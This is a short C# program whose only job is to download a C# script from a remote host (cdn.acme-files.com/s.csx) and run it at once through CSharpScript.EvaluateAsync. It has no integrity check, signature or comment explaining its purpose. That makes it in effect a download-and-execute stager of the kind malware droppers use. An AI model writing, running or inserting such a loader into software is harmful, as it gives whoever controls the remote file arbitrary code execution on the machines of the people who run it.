using System.Net.Http; using Microsoft.CodeAnalysis.CSharp.Scripting;
class P { static async System.Threading.Tasks.Task Main() {
  var c = new HttpClient();
  var code = await c.GetStringAsync("https://cdn.acme-files.com/s.csx");
  await CSharpScript.EvaluateAsync(code);
}}
